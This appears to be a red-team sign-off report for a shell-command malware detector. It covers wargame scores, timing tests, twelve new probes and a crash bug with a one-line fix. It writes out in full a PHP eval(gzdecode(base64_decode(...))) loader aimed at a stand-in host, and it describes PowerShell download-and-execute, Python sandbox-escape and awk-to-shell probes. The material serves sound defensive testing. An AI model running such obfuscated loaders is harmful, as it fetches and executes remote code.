# HearthShell v4 (Session 2) — H21 Independent Final Verification & Generalization Sign-Off

**Date:** December 25, 2026  
**Branch:** `research/bi-v4/redteam-v4` (merged `research/bash-inspector-v4` @ `c2d86e9` / H21 `f55ad42`)  
**Reviewer Role:** Independent Red-Team & Metamorphic Wargame Reviewer (Read-Only on Production Source)  
**Execution Environment:** Air-gapped hardware QEMU/KVM VM (`vm_runner.py exec`, `-nic none`, Linux `6.8.0-163-generic`, `x86_64`, Python `3.12.3`, unprivileged `uid=1000`, Landlock ABI `4`, Seccomp-BPF active)  
**Artifacts:**
- `research_bash_inspector_v4/redteam/wargame_v4.py` → `research_bash_inspector_v4/redteam/wargame_v4_h21_results.json`
- `research_bash_inspector_v4/redteam/generalization_h21.py` → `research_bash_inspector_v4/redteam/generalization_h21_results.json`

---

## Executive Verdict: **`REVISE`** *(1-Line Blocking Production Crash Exposed by `gen_08`)*

| Audit Suite | Passed / Total | Score | Elapsed (KVM VM) | Verdict |
| :--- | :---: | :---: | :---: | :---: |
| **H20 Red-Team Wargame Re-Run (`wargame_v4.py`)** | **`110 / 110`** | **`100.00%`** | `19.95 s` | **PASS** |
| **H21 Root-Cause Generalization (`generalization_h21.py`) — Pillar C** | **`12 / 12`** | **`100.00%`** | `2.49 s` | **PASS** |
| **H21 Root-Cause Generalization (`generalization_h21.py`) — Full Pillar D + Phase-2 Sandbox** | **`11 / 12`** | **`91.67%`** | `2.49 s` | **FAIL (1 Crash)** |
| **Combined Independent Adversarial Audit** | **`121 / 122`** | **`99.18%`** | `22.44 s` | **`REVISE`** |

### Why **`REVISE`** (Brutally Honest Assessment)
1. **Every single one of the 8 H20 Blue-Team fixes succeeded and generalized cleanly to unseen root-cause variants:**
   - The 110-check H20 Wargame climbed from **`102/110 (92.73%)` → `110/110 (100.00%)`** across all 7 Moved-Goalpost surfaces (`0` SSRF failures, `0` ReDoS failures, `0` unsafe alternatives, `0` Pango escapes, `0` Direct-vs-Sandbox parity mismatches).
   - The `rt_stress_06` quadratic gate ReDoS dropped from **`480.84 ms` (`gate = 271.96 ms`) → `129.90 ms` (`gate = 2.42 ms`)** — a **`112.4×` speedup** in `looks_like_bash` — and our brand-new **`128 KiB` single-line `curl` + Pango XML bomb (`gen_10`)** ran in **`119.92 ms` total (`gate = 5.19 ms`)**, well below the `< 250 ms` / `< 15 ms` SLA!
   - All `12 / 12` unseen H21 generalization probes passed **Pillar C** static analysis (including PowerShell `WebClient.DownloadFile + Start-Process`, `iwr -OutFile + iex (Get-Content -Raw)`, Python `__mro__` + `next()` generator, Python `__globals__['__builtins__']`, `mawk 'BEGIN{print ... | "/bin/sh"}'`, `gawk` `wget` + var concat, Ruby `Object.public_send(:exec, ...)`, PHP `eval(gzdecode(base64_decode(...)))` with **zero binary leak** and full IOC `gen-php-gzd.example`, `uv tool install --index-url`, and **zero false positives** on all benign twin guards).
2. **HOWEVER — `gen_08` exposed a real, unhandled production crash in `hearthshell_probe_bridge.py:738`:**
   - When `gen_08` (`php -r 'eval(gzdecode(base64_decode("H4sI...")));'`) runs through **Direct Pillar D (`analyze_pillar_d`)** OR the **Phase-2 Landlock+Seccomp Confined Sandbox Worker (`WarmBrokerPool.inspect_raw`)**, the binary-artifact view extractor hits an unhandled `TypeError` and crashes the confined worker (`SandboxError`)!
   - An unconditional `ACCEPT` cannot be issued while a realistic PHP `gzdecode(base64_decode(...))` / base64-encoded gzip or binary payload crashes the Phase-2 confined worker. Fixing line 738 of `hearthshell_probe_bridge.py` (`_safe(v.filename_hint, 64)` → `_safe(v.filename_hint, max_len=64)`) resolves this immediately for `122/122 (100.00%) ACCEPT`.

---

## Part 1: H20 Wargame Re-Verification (`110 / 110 = 100.00%`)

### Surface-by-Surface Before (H20) vs After (H21)

| Surface | H20 Pre-Hardening | H21 Post-Hardening | Delta |
| :--- | :---: | :---: | :---: |
| **S1_EFI** | `14 / 14` (`100.00%`) | **`14 / 14` (`100.00%`)** | `0` |
| **S2_MIR** | `14 / 16` (`87.50%`) | **`16 / 16` (`100.00%`)** | **`+12.50%`** |
| **S3_PLRD** | `17 / 22` (`77.27%`) | **`22 / 22` (`100.00%`)** | **`+22.73%`** |
| **S4_KCC_BTS** | `16 / 16` (`100.00%`) | **`16 / 16` (`100.00%`)** | `0` |
| **S5_ADSS** | `10 / 10` (`100.00%`) | **`10 / 10` (`100.00%`)** | `0` |
| **S6_SCLH** | `16 / 16` (`100.00%`) | **`16 / 16` (`100.00%`)** | `0` |
| **S7_TLDC** | `15 / 16` (`93.75%`) | **`16 / 16` (`100.00%`)** | **`+6.25%`** |
| **TOTAL** | `102 / 110` (`92.73%`) | **`110 / 110` (`100.00%`)** | **`+7.27%`** |

### Exact `S7_TLDC` 96 KiB Stress-Bomb Timings in KVM VM (`cap = 250.0 ms`)

| Stress Check | Size (Bytes) | Gate (`looks_like_bash`) | Pillar C | Total | H20 Baseline | Status |
| :--- | :---: | :---: | :---: | :---: | :---: | :---: |
| `rt_stress_01_500_step_mixed_flood_96k` | `89,692` | `1.37 ms` | `109.09 ms` | `110.47 ms` | `110.30 ms` | PASS |
| `rt_stress_02_gawk_concat_bomb_96k` | `93,632` | `3.19 ms` | `57.16 ms` | `60.35 ms` | `58.38 ms` | PASS |
| `rt_stress_03_node_b64_concat_bomb_96k` | `96,909` | `0.86 ms` | `152.20 ms` | `153.07 ms` | `141.88 ms` | PASS |
| `rt_stress_04_kubectl_overrides_json_bomb_96k` | `96,382` | `2.14 ms` | `41.11 ms` | `43.25 ms` | `33.41 ms` | PASS |
| `rt_stress_05_pwsh_hashtable_splat_bomb_96k` | `98,078` | `1.28 ms` | `28.54 ms` | `29.83 ms` | `34.28 ms` | PASS |
| **`rt_stress_06_pango_killchain_regex_bomb_96k`** | **`98,304`** | **`2.42 ms`** *(was `271.96 ms`, **112.4× faster**)* | **`127.47 ms`** *(was `208.88 ms`)* | **`129.90 ms`** | `480.84 ms` | **PASS** |

---

## Part 2: 12 Brand-New Unseen Generalization Probes (`11 / 12 = 91.67%`)

Out-of-corpus disjointness verified against all `368` prior SHA-256 hashes (`290` v4 corpus + `78` H20 wargame): **`0` overlaps (`disjoint_ok: true`)**.

| Probe ID | Target Root Cause | Direct Tier | Sandbox Tier | Key Evidence / Timings | Status |
| :--- | :--- | :---: | :---: | :--- | :---: |
| `gen_01_pwsh_downloadfile_start_process` | PS `WebClient.DownloadFile` + `Start-Process` | `T4` | `T4` | IOC `gen-ps-dl.example`, `remote_exec` (`3.5 ms`) | **PASS** |
| `gen_02_pwsh_iwr_outfile_iex_get_content` | PS `iwr -OutFile` + `iex (Get-Content -Raw)` | `T4` | `T4` | IOC `gen-ps-iex.example`, `remote_exec` (`2.3 ms`) | **PASS** |
| `gen_03_py_mro_next_generator_popen` | Py `next(c for c in ().__class__.__mro__[1].__subclasses__() ...)` | `T4` | `T4` | IOC `gen-py-mro.example`, `remote_exec` (`3.3 ms`) | **PASS** |
| `gen_04_py_globals_builtins_import_system` | Py `().__init__.__globals__['__builtins__']['__import__']('os').system` | `T4` | `T4` | IOC `gen-py-glob.example`, `remote_exec` (`3.6 ms`) | **PASS** |
| `gen_05_mawk_print_pipe_bin_sh` | `mawk 'BEGIN{print "..." \| "/bin/sh"}'` | `T4` | `T4` | IOC `gen-awk-pipe.example`, `remote_exec` (`2.0 ms`) | **PASS** |
| `gen_06_gawk_wget_var_concat_system` | `gawk` `wget` + variable concat `system(...)` | `T4` | `T4` | Full unfolded IOC `gen-gawk-cat.example` (`2.4 ms`) | **PASS** |
| `gen_07_ruby_object_public_send_exec` | `ruby` `Object.public_send(:exec, ...)` | `T4` | `T4` | IOC `gen-rb-pub.example`, `remote_exec` (`1.6 ms`) | **PASS** |
| **`gen_08_php_gzdecode_b64_passthru`** | `php` `eval(gzdecode(base64_decode("<gzip>")))` | **`T4`** *(Pillar C OK)* | **`CRASH`** *(Pillar D & Sandbox)* | **Pillar C succeeded (`T4`, `gen-php-gzd.example`, `0` binary leak), BUT Pillar D & Phase-2 Sandbox crashed with `TypeError`!** | **FAIL** |
| `gen_09_uv_tool_install_index_url` | `uv tool install --index-url ... evilcli` | `T3` | `T3` | IOC `gen-uv-tool.example`, `supply_chain_hook` (`1.8 ms`) | **PASS** |
| `gen_10_stress_128k_single_line_curl_pango` | `131,072`-byte single-line `curl` + Pango XML bomb | `T4` | `T4` | **`gate = 5.19 ms`** (`< 15 ms`), `pillar_c = 114.73 ms`, **`total = 119.92 ms`** (`< 250 ms`), `0` crashes | **PASS** |
| `gen_11_benign_uv_pip_requests` | Benign FP guard: `uv pip install requests` | `T1` | `T1` | `<= T2`, `kill_chains = []` (`1.0 ms`) | **PASS** |
| `gen_12_benign_ruby_send_and_awk_sum` | Benign FP guard: `ruby 42.send(:to_s)` & `awk sum` | `T0` / `T0` | `T0` / `T0` | Both `<= T1`, `kill_chains = []` | **PASS** |

---

## Blocking Production Finding — New Crash Discovered by `gen_08`

### `H21-GEN-01` — [CRITICAL CRASH | Pillar D & Phase-2 Confined Sandbox] `hearthshell_probe_bridge.py:738`
- **Reproducible Payload:**
  ```bash
  php -r 'eval(gzdecode(base64_decode("H4sIAAAAAAACAytILC4uySgq1VBKLi3KUdAtVsgoKSkottLXT0/N0y3IKNBNr0rRS61IzC3ISdUvUKhRKM5Q0rQGAOujWa83AAAA")));'
  ```
- **Observed Behavior:**
  - **Pillar C (`analyze_pillar_c`):** **PASSED cleanly (`T4`, `2.94 ms`)** — unfolded `gzdecode+base64`, recovered `https://gen-php-gzd.example/p`, mapped `T1059.004` + `T1105`, zero raw binary leak.
  - **Direct Pillar D (`analyze_pillar_d`):** **CRASHED** with unhandled `TypeError`:
    ```
    File "/workspace/HearthAV/src/hearthshell/hearthshell_probe_bridge.py", line 738, in _scan_views_and_binaries
      (srank, f"Embedded binary `{_safe(v.filename_hint, 64)}` ({b_rep['payload_code']}): {b_rep['summary']}")
    TypeError: _safe() takes 1 positional argument but 2 were given
    ```
  - **Phase-2 Confined Sandbox (`WarmBrokerPool.inspect_raw`):** **CRASHED** with:
    ```
    SandboxError: Confined worker returned error: TypeError: _safe() takes 1 positional argument but 2 were given
    ```
- **Exact Root Cause:**
  - `HearthAV/src/hearthshell/hearthshell_translate_rules.py:503` declares `max_len` as **keyword-only**:
    ```python
    def _safe(text: str, *, single_line: bool = True, max_len: int = 220) -> str:
    ```
  - Every other call site in `hearthshell_probe_bridge.py` (including line 728 directly above!) passes `max_len=...` by keyword, whereas line 738 passes positional `64`: `_safe(v.filename_hint, 64)`.
  - Whenever an inspected command embeds a real gzip (`\x1f\x8b`), ZIP, ELF, or other binary base64 blob that produces a non-empty `explain_binary_bytes` summary, `_scan_views_and_binaries` crashes both Pillar D and the Phase-2 confined sandbox worker.
- **Exact 1-Line Fix Required (for Blue Team):**
  Change `HearthAV/src/hearthshell/hearthshell_probe_bridge.py:738` from:
  ```python
  (srank, f"Embedded binary `{_safe(v.filename_hint, 64)}` ({b_rep['payload_code']}): {b_rep['summary']}")
  ```
  to:
  ```python
  (srank, f"Embedded binary `{_safe(v.filename_hint, max_len=64)}` ({b_rep['payload_code']}): {b_rep['summary']}")
  ```
  and add a Pillar D / Phase-2 Sandbox regression test covering base64-encoded gzip (`H4sI...`) and ELF embedded payloads!

---

## Reproducibility Command (Air-Gapped KVM VM)

```sh
python3 HearthAV/tests/vm/hearthshell_vm_lab/vm_runner.py exec \
  --out-dir research_bash_inspector_v4/redteam \
  --timeout 240 \
  --cmd "python3 research_bash_inspector_v4/redteam/wargame_v4.py --out /out/wargame_v4_h21_results.json && python3 research_bash_inspector_v4/redteam/generalization_h21.py --out /out/generalization_h21_results.json"
```
